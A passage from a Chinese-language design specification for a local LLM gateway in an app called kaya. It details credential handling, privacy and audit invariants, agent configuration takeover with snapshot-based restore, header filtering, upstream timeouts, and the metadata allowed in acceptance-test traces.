  是 `x-api-key`)。上游第一次 401 时,网关经壳层 hook 强制刷新并
  **重放一次**(新 bearer 通过占位符 / 别名硬断言后才原子替换路由);
  第二次 401 携带本跳 bearer 复核:**只有它仍是 current 凭据**才清掉
  route bearer 并置 expired 标记(UI 提示重新登录);若另一请求或重登已
  写入新 bearer,迟到的旧 401 不得遮蔽或清除新凭据。路由替换与清理都在
  快照写锁内按 expected bearer 条件执行。刷新失败把 401 原样透传;
  **无凭据类**失败同样按本跳 expected bearer 条件清 route bearer(变
  Passthrough),瞬时失败保留 route 供后续重试。**网关侧只持有解析后的 access
  bearer,仅在进程内存、不落盘**;OAuth token 包(access / refresh)只持久化
  在系统钥匙串(§8),**refresh token 不交给网关路由**,只在壳层刷新 hook
  内使用。网关审计零内容(只记实际路由的 `<provider_id>:<model_id>` 与
  类别计数);OAuth provider 不读残留的 api_key keychain 条目(auth_kind
  切换后的旧 key 不生效)。**端点白名单(review C-1)**:OAuth provider 的
  每个启用端点必须与目录 preset 声明的端点 **同 scheme + host + port** ——
  落库时与每次凭据解析时各校验一次(零网络,fail-closed);手改库 / 备份
  恢复 / UI 笔误把 base_url 指到别的 host 时,真实 access token(含刷新后
  的新 token)不会被发出去。
- **审计零内容**(spec §5/T12,硬不变量):命中事件进 audit JSONL
  (kind `gateway-scrub`,session 固定 `"gateway"`),只记类别计数 /
  字节数 / 路径 / agent / 动作;**绝不记 body / 真值 / 令牌还原值**
  (与现有 scrub 口径一致,有测试锁死)。审计写盘失败跨 sink 落
  warn 级 app_log(不阻断转发)。

**降级与自愈**(spec §3.3/§14.3/§14.5/§15.7;2026-10-14 严格边界改义):

- **退出写回(撤除)**:app 优雅退出 / 网关停止时,已绑定 agent 配置里的
  kaya 托管痕迹被**撤除**(`unapply_config`,幂等,不动用户自有配置)——
  严格边界后 kaya 不再写回任何直连配置(真实 base_url / key 永不落 agent
  配置);下次启动若网关启用再接回网关形态。
- **boot 对账自愈**:进程被 kill 没有写回机会(死配置窗口)——boot
  时对账「配置形态 vs 网关进程状态」,配置指网关而网关未运行 → 立即
  撤除 kaya 托管配置 + warn 级 app_log。**窗口期内的表现 = agent 请求报
  连接错误,重开 kaya 即愈**。
- **运行中的 agent 救不了**(声明为预期行为):写回 / 对账修复的是
  「未来启动的 agent」;网关停止 / 崩溃时**正在运行的** agent 进程
  (env 已注入 `ANTHROPIC_BASE_URL` 等)仍指死端口,请求失败直到用户
  重启该 agent(见 §12)。
- **dev/prod 双 variant 全局互斥**:`~/.kaya/gateway/owner.json`
  (variant + pid + 端口,0o600)声明所有权;后启动的 variant 检测到
  网关被另一 variant 持有时,自身开关置灰,不参与写配置;boot 对账
  顺带清理 stale owner。

**接入与退出:per-agent 开关 + 漂移裁决(2026-10-14,Phase 1.5,spec
§17,用户拍板;同日严格边界修正)**:

- **严格边界(2026-10-14):agent 配置期望态只剩两种** —— 网关形态
  (前提全满足:网关启用 && `via_gateway == true` && 非 claude 排除 &&
  条目有 key)与 **Revoke(无 kaya 配置)**:其余一切情况(网关未启用 /
  via=false / 无 key / claude 被排除)一律 `unapply_config` 撤除 kaya
  标记键(幂等,不动用户自有配置);kaya 痕迹全无时 sync 不把配置加回去。
  **直连期望态已彻底消除:真实 base_url / key 永不落 agent 配置文件**
  (此前「写回直连」的降级路径全部改为撤除)。
- **启用网关不改写任何 agent 配置**:总开关只起 127.0.0.1 listener;
  是否走网关是 **per-agent 开关**(「经网关路由」,Agents 面板每张绑定
  卡片上),**新绑定默认经网关接入(via=true)**。开关置位才触发该
  agent 的 Revoke ↔ 网关形态迁移 —— 配置写入仍收敛在 sync 收敛循环
  (`expected_form` 的网关前提:「enabled && via_gateway && 非
  claude_direct 排除 && 有 key」),写入口不变。
- **开关状态随绑定落库**(库文件 `bindings` 值升格为对象;2026-10-16
  供应商分层起为 `{provider_id, model_id, via_gateway, kaya_managed?}`):
  老 binding(裸字符串 / 缺 `model_id` 的 legacy 载体)首次读时一次性
  回填并落盘,via 回填值 = **网关启用中 || 该 agent 磁盘配置已是网关形态**
  (网关开着 → true 零打扰;crash 残留网关形态 → true 保参与者语义;
  其余 → false),回填后不再缺省。
- **用户改配置的裁决(三态)**:接入中的配置与期望一致 → 不动;
  **部分改动**(kaya 标记还在、值被外部改过)→ 不覆盖、不改回,记
  warn 级 app_log(`drift_conflict:<agent>`)+ 面板「外部已修改」徽标,
  等用户显式「重新接入」;**kaya 托管块被完整移除** → 视为主动取消:
  kaya 对配置文件**零写盘**(用户已自行移除 kaya 痕迹),sync 只落
  `via_gateway=false` 并记 info 日志(`gateway_via_revoked:<agent>`),
  此后该 agent 回到「绑定在、配置用户自管」形态,sync 不再碰它(配置
  已无 kaya 痕迹时不把 kaya 配置加回去)。误删 / 写坏一律落冲突侧
  (安全侧,宁可挂徽标也不替用户决定)。
- 隐私不变量不受影响:Agent 绑定投影仍只含 `via_gateway == true` 的绑定;
  未接入或未知 token 不再仅因此得到 401,而是按无身份 catalog 规则选路;
  占位符 / 别名绝不出网关、key 驻留内存、审计零内容照旧。

**Claude 排除开关**(spec §7.3/§16-E2;2026-10-14 严格边界改义):默认
已绑定 claude-code 流量也过网关(隐私故事完整:任何 agent 发往任何模型
的字节都过脱敏);Settings 网关区块的「Claude 直连」开关(配置字段沿用
`claude_direct`)语义为 **claude-code 不由 kaya 托管(排除)** —— 路由
不投影、配置期望态 = Revoke(撤除 kaya 标记键,不动用户自有配置),而
不是由 kaya 写一份直连配置。**Claude 订阅 OAuth 不代持**
(Anthropic ToS 明文禁止 intermediate,红线):claude-code 本体走自己
的 `/login`,OAuth 留在 CLI 自己的 keychain;Phase 1 网关只服务
「已绑定条目」的 agent(配置投影以 bindings 为唯一事实源,无绑定的
agent 不写任何 kaya 配置),OAuth 代持与未绑定形态的透传留后续阶段
(2026-10-17 Phase 3 起 Kimi device flow 已接入统一 resolver——token 仍
只存本机钥匙串,网关只收解析后的 bearer;OpenAI / Anthropic 的 OAuth
仍为 coming 占位,不启动、不代持)。**路由口径(Phase 1.6,2026-10-14,如实声明)**:
除绑定投影外,请求体别名命中**全量库条目目录**的同族条目即按该条目
选路并注入其 key(`resolve_alias_route`,未知 / 跨族别名结构化 400
fail-closed)——「谁能花哪条条目的 key」以目录 + 别名为准,不要求
该条目处于绑定状态;这与上文 key 驻留段(全量条目 key 驻留网关
内存)及本地威胁模型段同一口径。
同理,已绑定但条目**无可用凭据**的 agent(api_key 为空 / OAuth 未登录或
已过期)即使网关启用且已接入(via=true)也落 Revoke,撤除发生的那轮
记 warn 级 app_log(`gateway_no_key_revoked:<agent>`)+ 面板提示(2026-10-14
复审收口;2026-10-18 review 起 OAuth 的凭据判定是**本地 access token 非空 +
未标 expired + 端点过白名单**,零网络;`expired` 视同无凭据,同时影响网关
路由注入、Chat 解析与 agent 配置期望态,重新登录清除该标记后恢复网关形态):
网关没有凭据可注入,占位 token 只会顶掉 agent 自身的 auth 回落(出站无真
凭据注入 → 上游静默 401)。

**与既有 PII 规则的偏差(拍板,2026-10-13,如实声明)**:spec §6.6
原案的结构化 PII 含 IP 地址类,**Phase 1 不实现 IP 类检测**——编码
流量中 IP 高频低敏(loopback / RFC1918 为主),公网 IP 判定需要范围
逻辑,Phase 1 成本不成比例;spec 该行的 IP 登记为偏差,Phase 2 再
评估。**后果:经网关出站的请求里的公网 IP(如用户基础设施地址)
不脱敏**;用户可用用户令牌表手动覆盖个别地址。Chat 链路 scrub 的
既有行为不受此偏差影响。

网关只监听 `127.0.0.1`。应用内部监听默认开启。普通客户端和匿名模型目录须单独授权，升级保留可核验的旧设定。开启普通客户端访问后，能连接该端口的本机调用方可以按唯一模型别名使用已配置的上游额度。旧占位 token 可标识原 Agent 路由和 Codex 能力。真实 API key / OAuth bearer 由钥匙串解析，只进入网关发送所需的内存快照。

内置 Chat、辅助调用与 Codex 运行时使用保留前缀 `kayacp_` 的纯内存短期凭据（TTL 硬顶 `<= 900s`、`ZeroizingToken`，快照仅存 SHA-256 `token_key`），按闭集 `ConsumerKind`（生产态：`CodexMainChat`、`CodexSupervisor`、`NativeKayaChat`、`NativeAux`、`NativeIm(Feishu|Wecom|Slack|Remote)`；另 `CodexSidecar` 仅用于测试与资格夹具）签发，严格绑定网关监听端点（`127.0.0.1:<port>`）、OS 进程身份（PID + 启动时间）、不透明 `scope_id` 与完整路由身份以及快照 `revision`；`kayacp_` 校验失败均在本机网关拒绝、零上游请求。跨平台 `find_socket_owner` 属主校验边界：`Native*` 在 macOS、Windows 与 Linux 上均走真实 OS socket 属主查找（其它未知平台返回 `Unsupported`），而 `Codex*` consumer 仅在 macOS 上执行 `find_socket_owner`，在非 macOS 平台一律按 `Unsupported` fail-closed 拒绝（绝不以回环地址快捷放行）。`POST /_kaya/builtin/chat` 仅接受签发给该内部协议（`Protocol::BuiltinChat`）的 `NativeKayaChat`、`NativeAux`、`NativeIm(Feishu|Wecom|Slack|Remote)` consumer POST 请求（拒绝外部 `kayagw_*` 占位 token、非 POST 与所有 `Codex*` consumer）：其中 `NativeKayaChat` / `NativeAux` / `NativeIm(...)` 须先满足登录态与 `builtin_chat` 付费订阅授权（`ChatPrincipal::capture` + `BuiltinChatAuthorization` 在签发、换票与发送前复验）。`CodexSupervisor` 另绑定 `SupervisorBudget`。全部内部 consumer 均硬拒绝 ChatGPT 订阅路由（`UpstreamFlavor::ChatgptResponses`）。

包括 health 在内的全部路由在选路和读正文前另有一道 **Host 边界**:只接受
当前监听端口的 `127.0.0.1:<port>` 或 `localhost:<port>`(hostname 大小写
不敏感),缺失、伪造或错端口均返回 403 `kaya_gateway_host`,零上游。这阻断
利用 DNS rebinding 伪造 authority 的调用,但**不等于完整的浏览器隔离**:
远程网页仍可把 `http://127.0.0.1:<port>` 或 `http://localhost:<port>` 直接
作为目标;无自定义头的 GET,以及 `text/plain` 携带合法 JSON 的 POST,可能
作为 CORS simple request 无需预检就发出,Content-Type 不是安全边界。浏览器
能否读取响应还取决于 CORS、Private Network Access 等策略与实际环境,不得
宣称 Host 检查已消除全部远程网页读取面。当前接受的是本机进程无凭据调用,
以及浏览器策略允许时远程网页直接访问回环地址的残余调用与响应读取风险;
这不代表任何调用方天然可信,也不得描述为无安全风险。

**严格接管与快照整节(2026-10-19,全量模型目录接管,spec
`docs/superpowers/specs/2026-10-19-agent-gateway-full-catalog-takeover-design.md`
§7/§8/§13)**:agent「经网关接入」(`via_gateway=true`)后,kaya 托管
该 agent 的**模型面**(provider 块 / kaya 模型条目 / 默认模型指针 /
原生 picker·catalog 模型清单 / opencode 的 `enabled_providers` 隐藏
门),不托管 permissions / hooks / MCP / plugins / tune 等其它用户
设置。接管语义与隐私不变量:

- **快照 v2(整节)**:接管前逐键快照扩展为「keys + 整节 sections」
  (kimi 的 `providers` / `models` 表、opencode 的 `provider` 节 /
  `enabled_providers`、codex base 的对应键)——`~/.kaya/agent-config-
  snapshots/<agent>.json`,**目录 0o700 / 文件 0o600 原子写**;含用户
  原值(可能含用户自配第三方网关的 base_url / token),内容**绝不进
  日志 / 审计 / debug dump**,且 `agent-config-snapshots/**` 从所有
  诊断包 / debug 导出 / 支持文件里**显式排除**(有测试锁死)。
- **per-agent 文件锁 + 快照代际**:每 agent 一把文件锁
  (`<agent>.lock`,`create_new` + 陈旧锁清理)覆盖「读配置 → 快照
  捕获 → 写配置 → 读回校验」全临界区;**快照已存在就绝不覆盖**
  (两个实例同时接入时后写者复用,不覆盖别人的接管前原值);锁内写入
  一律 tmp+rename 原子写。
- **删除式接管(kimi)与合并恢复(spec §8.5)**:「接管时已存在」的非 kaya
  条目先快照再删除/隐藏;「接管后新增」的保留不删。恢复(Revoke /
  停网关 / 退出写回 / boot 崩溃对账四处共用同一实现)只补回快照里
  缺失的条目、**当前值优先**(留痕 `snapshot_merge_kept_current`,
  info 级),读回不一致记 `snapshot_restore_mismatch`(只记数量不记
  名称);恢复写盘走 `write_atomic` **不产 `.bak`**——`.bak` 只在
  常规配置写入与 v1→v2 快照升级两处既有路径出现(终裁语义见 spec
  §8.4,消除与原「恢复前先写 .bak」句的字面张力)。
- **v1 快照兼容与 v1→v2 升级**:v1 快照(无 sections)Revoke 永远可
  完成(纯摘除 + keys 写回,记 info `snapshot_v1_no_sections`,不
  阻塞);首次 sync 时升级——抓取非 kaya 整节进 v2 sections,原 v1
  文件留底 `<agent>.json.v1.bak`;抓取失败**不删**非 kaya 条目。
- **诊断排除**:快照(含 `.v1.bak`)同权限 0o600,且整目录排除在
  诊断导出外——快照是「真实 key 不落盘」口径的唯一明示例外,防护
  依赖 `~/.kaya` 域权限(§8.2 表)。
- **fail-closed 出站**:全量目录接管后,agent 的内容请求
  (含内部小任务——claude 标题生成的 small-fast / haiku 键、codex
  压缩/摘要、opencode 标题)默认**必须**带 `kaya/<别名>` 模型名;裸模型名
  在网关侧 400 `kaya_gateway_unmanaged_model`(自解释错误体:
  code / message / hint / docs_url),绝不转发;`GET|HEAD /health`、
  `/healthz` 探活本机自答 200、不要求 token、不计数不审计。网关
  拒绝日志只记 reason 类别,不记 body / 模型名。
  - **唯一窄例外是显式「全局接管 codex」的 ChatGPT Responses 路由**：
    base provider 写入内部头 `x-kaya-codex-global-takeover: 1`；普通
    `--profile kaya` 显式写入禁用值 `0`，避免 Codex 深合并时继承 base
    的启用值。仅当 Codex 占位 token、启用头与 ChatGPT Responses 绑定三者
    同时成立时，允许 Codex 切换内置裸模型名；Metadata、其它 agent、其它
    provider 与普通第三方工具仍按裸名 400。该头属于保留头，转发前剥离，
    绝不上行至 OpenAI，也不能由模型库自定义头注入。
- **边界与已知限制(如实声明)**:
  - v1→v2 库迁移后,既有 v2 store 里模型的 `slug=None` 是**过渡态**
    ——下次 upsert 该 provider 时经 `ensure_model_slugs` 回填,不做
    boot 全量清扫(过渡期内该 provider 的多模型行经 legacy 回退别名
    双查仍可解析,同族 ≥2 个启用模型时网关按 `RejectAmbiguous` 400,
    picker 侧「同族唯一才广告」收窄)。
  - Metadata 直通(如 anthropic `count_tokens`)的请求体带可解析
    `kaya/<alias>` 时,**别名原样上行**至绑定上游(Metadata 语义 =
    路由不改写、直通);只有 Content 请求才把别名重写回真实 model。
  - 快照 `.v1.bak` **恢复成功后随快照一并删除**(用户原值已写回配置,
    留底只是多余的**明文密钥副本**);恢复失败时**保留**(可能是用户
    原值的最后一份)。损坏快照(文件在但解析失败)boot 对账留 warn
    `snapshot_corrupt:<agent>` 且**保留文件**(不静默跳过、不自动
    删除);恢复写盘 `Err` 分支按 spec **重试一次**(快照保留,两轮都
    失败才判 `snapshot_restore_failed`)。
  - **「删 / 覆写用户自有值」一律以「能恢复」为前提**(2026-10-20,同一
    条契约覆盖三个面):
    - **根因(capture 侧)**:接管快照的「接管前状态未知」占位语义**只适用
      于盘上已经是 kaya 形态的配置**。capture 的实参取**盘上真实的 kaya
      标记状态**(读标记失败 → fail-closed 取「非占位」):无标记 = 盘上是
      用户自己的配置 → 走**真拍**,用户原值(`env.ANTHROPIC_API_KEY` /
      `env.ANTHROPIC_BASE_URL` / `env.ANTHROPIC_MODEL` / kimi 的
      `default_model` / opencode 的 `model` / 各 provider·models 整节)
      逐字进快照 → 接管时删掉 / 覆写它们**可恢复**(Revoke / 崩溃对账
      写回)。若快照里没有用户原值却照样删 / 覆写,就是不可恢复的数据损失。
    - **消费侧(删键)**:claude 的 `env.ANTHROPIC_API_KEY` 只在**快照里
      存着「将被删掉的盘上那个值」**时才删;快照没有 / 是旧值 → **保留**
      并留痕 `claude_user_api_key_kept:claude-code`。**思考能力 / 默认档键**
      (`ANTHROPIC_DEFAULT_{OPUS,SONNET,HAIKU}_MODEL_SUPPORTED_CAPABILITIES`、
      旧版 `env.CLAUDE_CODE_EFFORT_LEVEL` 及顶层 `effortLevel`)同一口径的
      **逐键所有权证据闸**:快照 `keys` 记着同一个值(或记着 `None` = 接管前不存在)
      才删;或当前值等于上一轮**真实 apply + 读回通过**记下的
      `last_applied_values` 才删;其余(旧 v2 快照没有这些键 / 无快照 /
      快照损坏)一律**保留**——旧快照恢复不回来,删了就是不可恢复的损失。
    - **消费侧(Revoke 的幂等性,2026-10-24)**:第二轮 Revoke 不得把上一轮
      恢复出来的**用户自有值**当 kaya 痕迹删掉。判据是「盘上还有没有
      **kaya 形状**的痕迹」(kaya 标记 / 占位 token / `kaya/` 别名 / kaya
      provider 块 / 接管快照还在),而不是「盘上有没有值」—— 否则
      `base_url` / `model` / token 会被无条件摘除且快照已删、恢复不回来。
    - **消费侧(覆写键)**:端点 / 模型指针类受管键(claude 的
      `env.ANTHROPIC_BASE_URL` / `env.ANTHROPIC_MODEL` / `model`、kimi 的
      `default_model`、opencode 的 `model`)在**盘上已是 kaya 形态**或**有
      一份真拍快照**时才覆写;两者皆无(快照缺失 / 只记了「不知道」)→
      **本轮不覆写**,只写 kaya 自有命名空间 + 留痕
      `takeover_not_restorable:<agent>`。
    - 删除式接管(kimi 外来条目 / opencode 外来 provider 块 / codex
      base)同样要求快照可用:快照不可用时只写 kaya 命名空间,不删。
    - **「用户改过值」的漂移**由 §17.4 裁决拦(标记在 + 值被改 → 冲突待
      裁决,不覆盖),上述闸只管「快照缺失 / 占位」这一类不可恢复面。
  - **真机验证清单**(发版前):claude `--settings` 隔离文件在旧版本
    claude 的兼容下限;opencode `enabled_providers` 门的版本阈值
    (当前启发式 1.18.0);codex catalog 的 vision modality 字段
    (2026-10-20 批次一改为按模型 vision 有效值覆写 `input_modalities`
    —— 字段名以本机 `codex debug models --bundled` 实测为准,目录里
    **没有** `supports_vision` 字段;写错字段会导致 catalog 解析失败,
    仍需真机确认)。

**批次一新增面(2026-10-20,模型网关 × Agent 配置可用性批次一,spec
`docs/superpowers/specs/2026-10-20-agent-gateway-usability-batch1-design.md`
§4/§5/§6/§9/§10)**:网关侧新增「provider 级自定义头」「会话指纹」
「上游挂死兜底」三块能力,外加桌面侧的供应商连通性自检与投影诊断
透明化。隐私口径:

- **provider 级自定义头 `extra_headers`(准敏感)**:模型库 v2 的
  `ModelProvider` 新增 `extra_headers`(`BTreeMap<头名, 值>`),随库
  文件 `~/.kaya/model-library.json` 落盘(0o600 原子写,与既有库文件
  同权限)。**值按准敏感数据处理**:绝不进 app_log / 审计 / debug
  dump / LLM 上下文;头名 / 头值**零留痕**(注入函数返回条数,但调用
  方当前**丢弃**该计数 —— 连「注入了 N 个头」都不记)。**本批次
  UI 无编辑控件**:值只经「目录预填」进入库文件(OpenCodeGo /
  OpenCode 预设由 overlay 预置 `x-opencode-session =
  $KAYA_SESSION_FINGERPRINT`;用户亦可直接改库文件)。值随 IPC 进入
  WebView 运行时镜像,用于草稿往返保留,不渲染、不进 localStorage
  persist、日志、审计或 LLM 上下文;语义校验全在 Rust 侧 upsert 漏斗。后续若加 UI,须
  提示「勿存放 API key 类凭据,凭据请用 API Key 字段」。
  - **保留名校验**:头名禁 `authorization` / `x-api-key` / `host` /
    `content-length` / `connection` / `transfer-encoding` /
    `accept-encoding` / `keep-alive` / `te` / `trailer` / `upgrade`
    与 `proxy-*` 前缀(与网关逐跳剥离面**同一张表**,单一来源
    `is_reserved_extra_header_name`),且必须是 ASCII token、≤64
    字符;值 ≤512 字节、禁控制字符。校验在模型库 upsert 漏斗,
    **非法拒写**。
  - **注入时序**:令牌化之后 → 鉴权注入 → `inject_extra_headers` →
    占位符硬断言。注入的头名 / 头值**同样过占位符断言**:占位 token
    (`kayagw_`)与别名(`kaya/`)两种形态都绝不出网关(字节级子串
    搜索,非法 UTF-8 头值不得绕过)。入站请求已自带同名头(大小写
    不敏感)→ 跳过注入(agent 自发的优先,端到端透传语义不变)。
    注入失败(非法头值 / 哨兵求值失败)按「跳过该头」降级,**不
    阻断请求**。
  - **自定义头不进 agent 配置**:它是**路由属性**,只在网关出站按
    provider 注入 —— 写进 agent 配置的头会被网关透传给所有上游
    provider(MiniMax 的头串到 DeepSeek),严格边界不变。
- **会话指纹 `$KAYA_SESSION_FINGERPRINT`**:自定义头值支持动态哨兵,
  请求期求值为会话指纹 = SHA-256(令牌化后 body 的 `system` + 首条
  user 消息,递归剥 `cache_control`)前 32 hex、加 `kaya-` 前缀。
  - **单向**:SHA-256 不可逆,指纹**不映射回内容**,不含任何可还原的
    正文片段(令牌是内容寻址 HMAC,真值不出哈希)。
  - **不出网关**:指纹只作为出站自定义头的值发往**该 provider 自己
    的端点**,不进日志 / 审计 / debug dump / LLM 上下文。
  - **兜底不落盘**:body 非聊天形态 / 求值失败 → 用路由级稳定随机值
    (`kaya-<uuid>`,随 `EntryRoute` 存活,**不落盘**;每次快照装配重新
    铸,跨快照不可预测 —— 会话亲和由 body 指纹承担,兜底只保证「有值
    可发」);未知 `$KAYA_` 哨兵 → 跳过该头,绝不把哨兵字面量发出
    网关。
- **逐跳头与内置双向闭集头投影**：通用路由在请求和响应两侧剥离逐跳头（拆解全部 `Connection` 字段的逗号列表，移除每个合法名称声明的头，略过非法名称片段）。对于云猴内置 `/chat` 通道（含桌面 Codex `ResponsesToChat` 适配与原生内部客户端），网关执行严格的双向闭集 HTTP 头投影：出站请求头从空集合构造，仅允许网关注入的当前有效路由 `Authorization: Bearer` 鉴权头与固定协议头 `Content-Type: application/json`、`Accept`（流式 `text/event-stream` / 非流式 `application/json`）、`Accept-Encoding: identity`（首次发送、401 刷新重放及兼容重试一致生效，绝不透传客户端会话/线程/窗口/Cookie/User-Agent 等关联元数据头）；入站响应头仅保留网关重建的固定静态 `Content-Type` 与至多单条经格式校验的 `Retry-After`。
- **上游挂死兜底**从首次出站开始共用 300s 预算，覆盖等待响应头、401 后等待
  OAuth 刷新、SSE 分类和非流式正文读取。超时返回结构化 504。已识别的 SSE
  使用字节空闲看门狗，默认 120s，可在 `stream_idle_timeout_secs` 配置。
  活跃 SSE 按字节空闲间隔继续运行。非流式成功与适配错误响应均分块读取,累计 body（含 SSE
  嗅探前缀）最多 64MiB；超出立即停止读取,按入站协议返回 502
  `kaya_gateway_upstream`,记 `upstream_error`,错误不含响应原文。
  大于 256 KiB 或有还原映射的非流式响应在阻塞工作线程处理，取消等待后
  仍由实际工作持有转发名额。非流式用量、终局和协议适配复用同一棵解析树，原生恢复及
  适配结果直接使用解析或转换后的 JSON 值。适配后与还原后的正文分别按编码大小校验。
  出站请求适配、用量选项和原生 ChatGPT 历史归一化也复用隐私处理后的 JSON 树。
  需要对大请求求值的会话指纹同样移出 I/O 线程。同一出站正文的 OAuth 重放复用指纹计算，
  正文替换后重新求值，路由兜底由当次尝试确定。首次计算单遍校验出站正文，仅保留 `system`
  与首条 `user` 消息，将规范编码直接写入哈希。
  Agent 向本机网关完整上传请求体的总预算为 30s。内容请求连续 5s 未收到
  非空数据时返回 408 并释放转发名额。
  出站明确请求 `Accept-Encoding: identity`。上游仍发送编码正文时返回固定协议
  错误，保留上游错误状态与 `Retry-After`。
  断流时按入站协议结束：Anthropic 用 `event: error`，Chat 用错误 chunk
  加 `[DONE]`。Responses 按已交付的响应 ID 与下一个序号发 `response.failed`，
  尚无响应身份时发独立 `error`。原生 SSE 已发送半个事件时直接关闭响应，
  避免补分隔符使未完成的工具或成功终局生效。Responses 上游转为 Chat 或
  Anthropic 时，EOF 残帧不参与正文、工具或终局补齐。
  app_log warn `gateway_upstream_idle_timeout` /
  `gateway_upstream_stream_error` / `gateway_upstream_nonstream_timeout` /
  `gateway_upstream_headers_timeout`
  **零内容**:不记 body、不记 URL、不记 key、不记响应体。四者都带
  `route_entry` = 实际路由的 `<provider_id>:<model_id>` —— **模型 id
  属配置元数据,可携带**(与 `gateway_projection_excluded` 一节里
  模型 id 的口径相同),它不是「内容」。秒数只有 idle / 非流式总超时 /
  响应头超时三个事件带(`idle_secs` / `timeout_secs`);**断流事件
  `gateway_upstream_stream_error` 不记秒数**(断流没有空闲窗口可记)。
  计数经 `gateway_get_status` 的 `upstream_timeouts` /
  `upstream_stream_errors` 透出(纯计数)。
- **Chat 入站流失败诊断(2026-11-22)**:Chat→Responses 适配流内,上游显式
  `event: error` / `response.failed`、干净 EOF 缺终局(截断)、事件解析失败
  (非 UTF-8 / 非 JSON)或单事件 / 总流限额时,转发层在下发错误终帧**之前**
  先完成恢复计数、真实 usage 归账与请求事件 `upstream_error`(保留真实上游
  状态)结算,并立即关闭上游读取,不等 EOF / idle(客户端读到错误帧即关
  body,失败不得被 Drop 兜底误记 `client_aborted`)。app_log warn
  `gateway_chat_responses_stream_failed` 只带固定键:`agent` /
  `route_entry` / `reason`(固定短码:`upstream_error_event` /
  `upstream_response_failed` / `missing_terminal` / `invalid_event_utf8` /
  `invalid_event_json` / `invalid_tool_call` / `event_limit` / `stream_limit`)/ 可选
  `request_id` / 可选 `upstream_code`(仅白名单静态串:`server_error` /
  `invalid_request_error` / `rate_limit_exceeded` /
  `context_length_exceeded` / `invalid_prompt`;未知码一律省略)——
  **零内容**:不读也不记上游 `message` / `param`,不透传任意 code 字符串。
- **投影诊断透明化(2026-10-20 批次一 §5)**:投影被四条件排除的模型
  不再静默丢弃 —— `gateway_get_status.projection_diag` 回传
  per-agent 明细(provider_id / provider_name / model_id / reason)。
  **模型 id 属配置元数据,可携带**(让用户看得见「为什么没接进来」);
  但 app_log `gateway_projection_excluded` **只记计数与 reason 分布,
  不记模型 id 清单** —— 与审计零内容口径一致。
- **供应商连通性自检 `model_provider_test_connection`**:桌面侧命令,
  语义是「端点能不能完成一次 HTTP round-trip」——
  - **凭据只进鉴权头**:`Authorization: Bearer`(api_key 的
    chat/openai 与**所有**协议的 OAuth)或 `x-api-key` +
    `anthropic-version`(api_key + anthropic);本地端点(Ollama /
    vLLM 类)允许免 key 探测。凭据不进 URL、不进 body、不进日志。
  - **响应 body ≤64 KiB 读完即弃**:不解析、不落盘、不进日志。判定在
    **headers 到达时**即刻完成(body 拖死不得把一个已应答的 200 改判
    成 timeout)。
  - **任何 HTTP 响应都算端点可达**:2xx/3xx → `ok`;401/403 → `auth`
    (「可达,凭据可能无效」);其余 → `http_status` +
    `http_status:<code>`;超时 → `timeout`;传输失败 → `network`;
    oauth 未登录 / 过期 → `skipped_oauth`(**零网络**)。**不验证模型
    可用性**、**不写库**、无轮询。
  - **固定哨兵错误族**:预检失败(库读 / keychain 读 / 无端点 / 非法
    base_url / 远程缺 key / provider 不存在)一律复用 `model_fetch_*`
    哨兵,原始错误串**不上 wire**(前端按哨兵本地化)。app_log 只记
    `{provider_id(钳制), status, latency_ms, error}` —— URL / key /
    body 不进日志。

### 7.12 桌面验收：trace / 证据 / 只读查询（2026-11-10）

`npm run dev:verify`（isolated-test 构建 + 官方嵌入式 WebDriver + 固定场景闭集）产生的
trace、证据查询与后端日志 verify 段，只允许**结构元数据**，边界如下：

- **trace 行（`trace.jsonl`）固定字段白名单**：`action_seq`（动作序号）、`run_id` /
  `scenario_id` / `revision`（run 与动作身份）、`route`（W3C 闭集路由，
  ≤64 字符）、`started_ms` / `duration_ms`（时刻与耗时）、`outcome`（`ok|error|unknown`
  闭集）、`w3c_error`（固定错误码，≤128 字符）、`bytes_in` / `bytes_out`（字节计数）、
  `testid`（闭集标识）。查询侧做严格投影：未知键 / 坏形状标 `degraded`，不整块透出。
- **W3C 错误信封是 `{ok:false, code, stage}`**（不是 `error` 键）：`code` 是固定错误
  码词汇（如 `read_only_failed` / `writer_mismatch` / `writer_store_contended` /
  `verify_baseline_unknown` / `agent_runtime_not_idle` 等），`stage` 是固定探测阶段闭集；
  绝不携带自由错误文本、selector 自由文本、上游 error message、请求/响应 body。
- **native probe 的结构化 DTO `{value, error}`**（恰一非空）：`value` 是**闭集字段值**
  （思考档位 / 权限 preset 等固定 token；映射不到时为固定 `unknown`），`error` 是固定
  错误码。它是当轮真实字段值的唯一窄出口：只在 `isolated-test` feature 下可用，
  agent / 字段双闭集，**feature-off 固定码拒绝，生产行为零变化**；探测是只读交互，
  不改配置、不创建 coordination Effect / Claim。
- **`RuntimeIdleProof.sample_seq`**（只读重签状态查询透出）：全局单调签发序号，含义是
  「每次 watcher 重新签发 idle proof 取新号」，验收链用它区分探测前旧证明与探测后
  重签的新证明（同指纹饱和重渲染下时间戳 / 指纹都不可区分）。同查询还透出
  `elapsed_ms`（采样年龄）等结构元数据。**sample_seq 是纯结构序号，不含帧内容、
  指纹或屏幕正文**；`Debug` 实现也不暴露它们。
- **run / action id 与配置路径**：`run_id` 是 12 位小写十六进制（合成身份，不含设备
  信息）；`action_seq` / `revision` 是有界整数序号；证据投影里的路径只到**配置根与
  白名单前缀**（如 `.codex/`、`.local/share/opencode/`），用于越界写判定，**不含配置
  正文**。报告（`~/.kaya-dev-home/reports/<checkout>/<run>.json`，0700/0600）同样只含
  结构化判定与计数。
- **明确不含**：终端正文 / 屏尾内容、typed text（打入 TUI 的输入正文）、配置正文 /
  配置值、token / OAuth 凭据 / API key、自由错误文本。连接文件里的 token 只用于文件
  形态校验，绝不进任何工具输出；evidence MCP 无任意路径入口（固定操作闭集 + 根内
  realpath 校验 + symlink 拒绝 + 有界输出）。
- feature-off 拒绝与 synthetic secret 边界不变：验收 fixture 的 synthetic 凭据不进
  任何日志 / trace / 报告 / 工具输出；正式版（无 isolated-test）不注册任何验收
  listener，上述通道在生产不存在。

### agent 上下文分层(2026-09-24)

- **活动台账与定位注入**:watcher 事件(payload 出口已过 scrub)在注册表内滚动保留每 agent 最近 20 条状态摘要,连同 cwd（由 watcher 核对可协作进程的身份、启动时间和实际目录）、pane 项目标签(用户自填)、kaya 自己的派发记录,经既有指纹去重注入 LLM 上下文;信任等级与既有态势块一致,不新增外发面。注册表纯内存,不落盘；这里的“纯内存”仅指 watcher registry / 活动台账，独立协调事件与项目路径元数据的 SQLite 持久化边界见上节「协调事件与项目元数据」。
